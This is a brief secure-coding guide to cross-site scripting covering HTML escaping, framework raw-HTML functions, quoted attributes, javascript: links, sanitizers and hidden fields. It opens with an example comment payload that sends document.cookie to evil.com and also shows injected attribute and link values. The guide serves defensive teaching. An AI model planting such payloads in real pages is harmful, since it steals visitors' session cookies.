A visitor leaves a comment:

```html
<img src="x" onerror="fetch('https://evil.com?c=' + document.cookie)">
```

If the site puts it into the page as it is, **everyone** who opens the page will run the attacker's code. This is **XSS** (cross-site scripting), the most common vulnerability of the web.

## Escaping

Everything that comes from a person is put out as text:

| Character | Entity |
| --- | --- |
| `&` | `&amp;` |
| `<` | `&lt;` |
| `>` | `&gt;` |
| `"` | `&quot;` |
| `'` | `&#39;` |

Frameworks (React, Angular, Razor) do this by themselves until you ask for "raw HTML": `dangerouslySetInnerHTML`, `[innerHTML]`, `@Html.Raw`. In JavaScript: `textContent`, not `innerHTML`.

Attribute values must **always be in quotes**: `<input value=Olena>` with the name `x onfocus=alert(1)` gets a new attribute.

## Links are dangerous, too

```html
<a href="javascript:alert(1)">My site</a>
```

Escaping won't help here: check that the address begins with `https://` or `/`.

## If you need real HTML

Say, from a text editor. Then it's cleaned by a **sanitizer** that leaves only the allowed tags: DOMPurify in the browser, HtmlSanitizer in .NET. Don't write your own with regular expressions.

## What else isn't a secret

HTML comments, `hidden` fields, `data-*`, `disabled` buttons: everyone sees and changes them. Don't keep passwords and keys there, and check rights on the server.
